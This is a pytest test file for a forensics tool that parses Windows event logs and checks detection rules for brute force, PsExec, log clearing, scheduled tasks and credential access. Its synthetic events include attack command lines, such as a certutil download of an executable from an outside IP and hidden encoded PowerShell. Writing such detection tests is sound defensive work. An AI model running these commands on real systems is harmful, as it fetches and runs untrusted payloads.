from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone

import pytest

from dfir_agent.analysis.detections import (
    rule_account_changes,
    rule_audit_log_cleared,
    rule_brute_force,
    rule_defender_and_sysmon,
    rule_external_logons,
    rule_scheduled_tasks,
    rule_service_installs,
    rule_suspicious_patterns,
    run_all_detections,
)
from dfir_agent.analysis.event_semantics import event_name
from dfir_agent.analysis.ioc import IOCIndex
from dfir_agent.db import CaseDB
from dfir_agent.parsers.evtx_parser import import_evtx_file, parse_event_xml
from tests.conftest import FIXTURES


@pytest.fixture(scope="module")
def parsed_security(tmp_path_factory):
    tmp = tmp_path_factory.mktemp("evtx")
    db_path = tmp / "case.db"
    db = CaseDB(db_path)
    db.ensure_case("evtx fixture")
    eid, _ = db.add_evidence(path=str(FIXTURES / "security.evtx"), sha256="e" * 64, size=1, kind="evtx")
    stats = import_evtx_file(db, eid, FIXTURES / "security.evtx", IOCIndex(db))
    db.conn.commit()
    yield db, eid, stats
    db.close()


def _add_evtx(db: CaseDB, evidence_id: int, event_id: int, ts: str, data: dict, *, channel: str = "Security", computer: str = "HOST1", user: str | None = None) -> int:
    cur = db.conn.execute(
        "INSERT INTO evtx_records (evidence_id, source_file, timestamp, channel, event_id, computer, user_name, record_id, level, provider, summary, data_json, raw_xml, created_at) "
        "VALUES (?, 'synthetic.evtx', ?, ?, ?, ?, ?, '1', '0', 'TestProvider', ?, ?, '', '2026-01-01T00:00:00Z')",
        (evidence_id, ts, channel, event_id, computer, user, f"Event {event_id} {json.dumps(data)[:120]}", json.dumps(data)),
    )
    db.conn.commit()
    return int(cur.lastrowid)


def _iso(dt: datetime) -> str:
    return dt.astimezone(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def _new_db() -> tuple[CaseDB, int]:
    db = CaseDB(":memory:")
    db.ensure_case("rules")
    eid, _ = db.add_evidence(path="/tmp/synthetic.evtx", sha256="s" * 64, size=1, kind="evtx")
    return db, eid


def test_real_security_evtx_parsing(parsed_security):
    db, eid, stats = parsed_security
    assert stats["parsed"] == 2261
    assert stats["errors"] == 0
    assert stats["channels"] == {"Security": 2261}
    assert stats["event_counts"]["4624"] > 500
    assert stats["first_timestamp"].startswith("2016-07-08T18:12:51")
    assert stats["last_timestamp"].startswith("2017-04-14")
    row = db.conn.execute("SELECT * FROM evtx_records WHERE event_id = 4720 AND data_json LIKE '%fsir%' LIMIT 1").fetchone()
    assert row is not None
    data = json.loads(row["data_json"])
    assert data["TargetUserName"] == "fsir"
    assert row["channel"] == "Security" and row["computer"]
    assert "fsir" in row["summary"]
    # Timeline and IOC indexing happened during import
    assert db.conn.execute("SELECT COUNT(*) FROM timeline WHERE evidence_id = ?", (eid,)).fetchone()[0] == 2261
    # Windows path strings inside event data must not leak phantom domains/hashes
    assert db.conn.execute("SELECT COUNT(*) FROM iocs WHERE type = 'domain' AND normalized LIKE '%microsoft.net%'").fetchone()[0] == 0
    # Detections over the real log
    results = run_all_detections(db)
    assert results["account_changes"] >= 4
    titles = {f["title"] for f in db.list_findings()}
    assert any("User account 'fsir' created" in t for t in titles)
    assert any("Account 'fsir' added to group 'Administrators'" in t for t in titles)
    assert any("Account 'archir' added to group 'Administrators'" in t for t in titles)
    # every evidence ref validates
    for f in db.list_findings():
        valid, invalid = db.validate_refs(f["evidence_refs_json"])
        assert invalid == [] and len(valid) == len(f["evidence_refs_json"])


def test_parse_event_xml_extracts_eventdata_and_userdata():
    xml = """<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>
    <Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4625</EventID><Level>0</Level>
    <TimeCreated SystemTime="2024-01-02 03:04:05.123456+00:00"/><EventRecordID>77</EventRecordID>
    <Channel>Security</Channel><Computer>DC01</Computer><Security UserID="S-1-5-18"/></System>
    <EventData><Data Name="TargetUserName">alice</Data><Data Name="IpAddress">45.33.32.156</Data>
    <Data Name="LogonType">3</Data><Data Name="SubStatus">0xc000006d</Data></EventData></Event>"""
    rec = parse_event_xml(xml)
    assert rec["event_id"] == 4625 and rec["channel"] == "Security" and rec["computer"] == "DC01"
    assert rec["timestamp"] == "2024-01-02T03:04:05.123456Z"
    assert rec["user_name"] == "alice"
    assert rec["data"]["IpAddress"] == "45.33.32.156"
    assert "Failed logon" in rec["summary"] and "alice" in rec["summary"]
    assert event_name(4625) == "Failed logon"


def test_external_logon_with_special_privileges():
    db, eid = _new_db()
    _add_evtx(db, eid, 4624, "2024-05-01T10:00:00.000000Z", {"TargetUserName": "bob", "LogonType": "10", "IpAddress": "45.33.32.156", "TargetLogonId": "0xabc", "WorkstationName": "LAPTOP"})
    _add_evtx(db, eid, 4672, "2024-05-01T10:00:01.000000Z", {"SubjectUserName": "bob", "SubjectLogonId": "0xabc"})
    _add_evtx(db, eid, 4624, "2024-05-01T10:05:00.000000Z", {"TargetUserName": "carol", "LogonType": "10", "IpAddress": "10.0.0.8", "TargetLogonId": "0xdef"})
    assert rule_external_logons(db) == 1
    f = db.list_findings()[0]
    assert f["severity"] == "high" and f["confidence"] == "medium"
    assert f["title"] == "External RDP logon: bob from 45.33.32.156"
    assert "4672" in f["description"] or "special-privilege" in f["description"]
    assert any(r.startswith("evtx:") for r in f["evidence_refs_json"]) and len(f["evidence_refs_json"]) == 2
    assert "T1021.001" in f["mitre_json"]
    db.close()


def test_brute_force_and_password_spray():
    db, eid = _new_db()
    base = datetime(2024, 5, 2, 12, 0, 0, tzinfo=timezone.utc)
    for i in range(6):
        _add_evtx(db, eid, 4625, _iso(base + timedelta(minutes=i)), {"TargetUserName": "alice", "IpAddress": "45.33.32.156", "LogonType": "3"})
    _add_evtx(db, eid, 4624, _iso(base + timedelta(minutes=10)), {"TargetUserName": "alice", "IpAddress": "45.33.32.156", "LogonType": "10"})
    # spraying from a different source across five accounts
    for i, user in enumerate(["u1", "u2", "u3", "u4", "u5"]):
        _add_evtx(db, eid, 4625, _iso(base + timedelta(minutes=i)), {"TargetUserName": user, "IpAddress": "93.184.216.34", "LogonType": "3"})
    created = rule_brute_force(db)
    assert created == 2
    findings = {f["rule_id"]: f for f in db.list_findings()}
    bf = findings["evtx_brute_force"]
    assert "alice" in bf["title"] and "45.33.32.156" in bf["title"]
    assert bf["severity"] == "high" and bf["confidence"] == "high"
    assert "successful logon" in bf["description"].lower()
    assert len(bf["evidence_refs_json"]) == 7
    spray = findings["evtx_password_spray"]
    assert "93.184.216.34" in spray["title"] and "5 accounts" in spray["title"]
    assert spray["mitre_json"] == ["T1110.003"]
    db.close()


def test_service_install_grouping_and_known_tool():
    db, eid = _new_db()
    for minute in (0, 5, 9, 20):
        _add_evtx(db, eid, 7045, f"2024-05-03T12:{minute:02d}:00.000000Z", {"ServiceName": "PsExec", "ImagePath": "%SystemRoot%\\PSEXESVC.EXE", "ServiceType": "user mode service", "StartType": "demand start", "AccountName": "LocalSystem"})
    _add_evtx(db, eid, 7045, "2024-05-03T13:00:00.000000Z", {"ServiceName": "VendorAgent", "ImagePath": "C:\\Program Files\\Vendor\\agent.exe", "ServiceType": "user mode service", "StartType": "auto start", "AccountName": "LocalSystem"})
    assert rule_service_installs(db) == 2
    by_title = {f["title"]: f for f in db.list_findings()}
    ps = [f for t, f in by_title.items() if "PsExec" in t][0]
    assert ps["severity"] == "high" and ps["confidence"] == "high"
    assert len(ps["evidence_refs_json"]) == 4  # grouped, not overwritten per row
    assert "T1021.002" in ps["mitre_json"]
    vendor = [f for t, f in by_title.items() if "VendorAgent" in t][0]
    assert vendor["severity"] == "medium" and vendor["confidence"] == "low"
    db.close()


def test_audit_clear_and_suspicious_command_patterns():
    db, eid = _new_db()
    _add_evtx(db, eid, 1102, "2024-05-04T01:00:00.000000Z", {"SubjectUserName": "admin", "SubjectDomainName": "CORP"})
    _add_evtx(db, eid, 4688, "2024-05-04T01:01:00.000000Z", {"NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -NoP -W hidden -EncodedCommand SQBFAFgA", "ParentProcessName": "C:\\Windows\\System32\\cmd.exe", "SubjectUserName": "alice"})
    _add_evtx(db, eid, 4688, "2024-05-04T01:02:00.000000Z", {"NewProcessName": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://45.33.32.156/a.exe C:\\Users\\Public\\a.exe", "SubjectUserName": "alice"})
    assert rule_audit_log_cleared(db) == 1
    assert rule_suspicious_patterns(db) == 2
    findings = {f["rule_id"]: f for f in db.list_findings()}
    assert findings["evtx_audit_log_cleared"]["severity"] == "high"
    assert "T1070.001" in findings["evtx_audit_log_cleared"]["mitre_json"]
    ps = findings["suspicious:encoded_powershell"]
    assert ps["severity"] == "high" and ps["confidence"] == "high"
    assert len(ps["evidence_refs_json"]) == 1 and ps["evidence_refs_json"][0].startswith("evtx:")
    cert = findings["suspicious:certutil_download"]
    assert "certutil" in cert["title"].lower() or "Certutil" in cert["title"]
    db.close()


def test_scheduled_task_and_defender_grouping(parsed_security):
    db, _eid = _new_db()
    eid = 1
    task_xml = '<Task><RegistrationInfo><URI>\\Updater</URI></RegistrationInfo><Actions><Exec><Command>powershell.exe</Command><Arguments>-enc SQBFAFgA</Arguments></Exec></Actions></Task>'
    _add_evtx(db, eid, 4698, "2024-05-05T01:00:00Z", {"TaskName": "\\Updater", "TaskContent": task_xml, "SubjectUserName": "alice"})
    _add_evtx(db, eid, 4698, "2024-05-05T02:00:00Z", {"TaskName": "\\Updater", "TaskContent": task_xml, "SubjectUserName": "alice"})
    _add_evtx(db, eid, 1116, "2024-05-05T03:00:00Z", {"ThreatName": "Trojan:Win32/Test", "Severity": "Severe", "Path": "C:\\Users\\Public\\a.exe", "Action": "Quarantine"}, channel="Microsoft-Windows-Windows Defender/Operational")
    _add_evtx(db, eid, 10, "2024-05-05T03:01:00Z", {"SourceImage": "C:\\Users\\Public\\a.exe", "TargetImage": "C:\\Windows\\System32\\lsass.exe", "GrantedAccess": "0x1010", "User": "CORP\\alice"}, channel="Microsoft-Windows-Sysmon/Operational")
    assert rule_scheduled_tasks(db) == 1
    assert rule_defender_and_sysmon(db) == 2
    by_rule = {f["rule_id"]: f for f in db.list_findings()}
    task = by_rule["evtx_scheduled_task"]
    assert task["severity"] == "high" and len(task["evidence_refs_json"]) == 2
    assert by_rule["evtx_defender_detection"]["severity"] == "critical"
    assert by_rule["evtx_sysmon_lsass_access"]["category"] == "credential_access"
    assert by_rule["evtx_sysmon_lsass_access"]["evidence_refs_json"][0].startswith("evtx:")
    db.close()
